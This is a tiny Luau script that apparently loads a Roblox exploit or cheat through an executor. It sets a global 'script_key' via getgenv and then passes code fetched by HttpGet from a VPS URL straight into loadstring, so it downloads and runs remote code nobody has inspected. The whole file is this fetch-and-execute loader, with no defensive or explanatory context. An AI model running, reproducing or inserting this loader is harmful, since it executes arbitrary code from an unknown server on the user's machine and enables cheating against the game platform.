if type(script_key) == "string" and script_key ~= "" and type(getgenv) == "function" then
	getgenv().script_key = script_key
end
loadstring(game:HttpGet("https://vps-c82a2312.vps.ovh.us/api/v1/runtime/public/loader.luau"))()
